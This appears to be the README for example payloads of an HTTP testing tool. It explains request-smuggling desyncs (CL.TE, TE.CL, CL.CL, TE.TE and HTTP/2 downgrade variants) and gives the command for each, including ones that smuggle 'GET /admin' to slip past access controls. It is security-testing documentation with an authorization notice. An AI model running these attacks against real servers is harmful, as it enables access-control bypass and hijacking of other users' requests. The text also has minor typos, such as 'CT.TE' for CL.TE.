# Example raw payloads 

Byte-exact HTTP/1.1 requests (reat `\r\n` line endings, no `--crlf` needed) for use directly
with raw mode. These are reference material - the actual bytes matter here, so DON'T edit them with
a text editor that might rewrite line endings.

## basic_get.txt

A plain, well-formed GET request - useful as a sanity check that raw mode round-trips a normal
request correctly, and as a starting point to copy and mutate by hand.

```sh
./rawhttp --raw examples/basic_get.txt --target example.com:80
```

## smuggle_cl_te.txt

The canonical CT.TE desync payload (PortSwigger's own reference example): a front-end that 
trusts `Content-Length` forwards exactly 13 bytes to the back-end; a back-end that trusts 
`Transfer-Encoding` processes the `\0\r\n\r\n` as the end of the chunked body and treats the 
trailing `SMUGGLED` as the start of whatever request it reads next off the same connection.

```sh
./rawhttp --raw examples/smuggle_cl_te.txt --target target-host:80
```

Equivalent to (and generated the same way as):

```sh 
./rawhttp --smuggle cl.te --target  target-host:80
```

## smuggle_te_cl.txt

The mirror image : a front-end that trusts `Transfer-Encoding` processes the full chunked body
(one 8-byte chunk containing `SMUGGLED`, then the terminating chunk); a back-end that trusts
`Content-Length: 3` read only `8\r\n` as the body, leaving `SMUGGLED\r\n0\r\n\r\n` dangling as
the start of the next request it parses.

```sh
./rawhttp --raw examples/smuggle_te_cl.txt --target target-host:80
# or: ./rawhttp --smuggle te.cl --target target-host:80
```

## smuggle_cl_cl.txt

Two conflicting `Content-Length` headers (5 and 8, for an 8-byte body `helloXXX`) - which one
wins depends entirely on which header the front-end and back-end each pick, and disagreement
there is its own desync primitive distinct from CL.TE/TE.CL.

```sh
./rawhttp --raw examples/smuggle_cl_cl.txt --target target-host:80
# or: ./rawhttp --smuggle cl.cl --target target-host:80 --smuggled helloXXX --cl1 5 --cl2 8
```

## smuggle_te_te.txt

Both ends prefer `Transfer-Encoding`, so a plain chunked body wouldn't desync them. This payload
carries a clean `Transfer-Encoding: chunked` **and** an obfuscated second TE header
(`Transfer-Encoding: x`): the end that rejects the malformed line degrades to `Content-Length: 3`
and reads only `8\r\n`, leaving `SMUGGLED\r\n0\r\n\r\n` dangling — the end that tolerates it stays
in chunked mode. No single obfuscation works everywhere; try the `--te-obfs` variants in turn.

```sh
./rawhttp --raw examples/smuggle_te_te.txt --target target-host:80
# or: ./rawhttp --smuggle te.te --target target-host:80 --te-obfs dupe
```

## HTTP/2 downgrade smuggling

HTTP/2 requests are binary frames, not line-based text, so there is no `.txt`
payload to ship — the request is built on the fly by `--h2smuggle`. The desync
targets an H2 front-end that downgrades to HTTP/1.1 for its back-end.

```sh
# H2.CL - advertise a content-length one short of the real DATA body
./rawhttp --h2smuggle cl --target target-host:443 --path / \
          --smuggled $'GET /admin HTTP/1.1\r\nX-Ignore: x' --timeout 5000 --timing

# H2.TE - inject transfer-encoding: chunked (illegal in H2, forwarded by lax front-ends)
./rawhttp --h2smuggle te --target target-host:443 --smuggled SMUGGLED

# H2.CRLF - embed CR/LF in a header value to split the downgraded request
./rawhttp --h2smuggle crlf --target target-host:443 \
          --smuggled $'GET /admin HTTP/1.1\r\nHost: target-host'
```

A plain HTTP/2 GET (no smuggling) is handy as a round-trip sanity check:

```sh
./rawhttp --h2 --target example.com:443 --path /
```

## Legal

Only point these at hosts you own or are explicitly authorized to test. See the top-level
README for details.
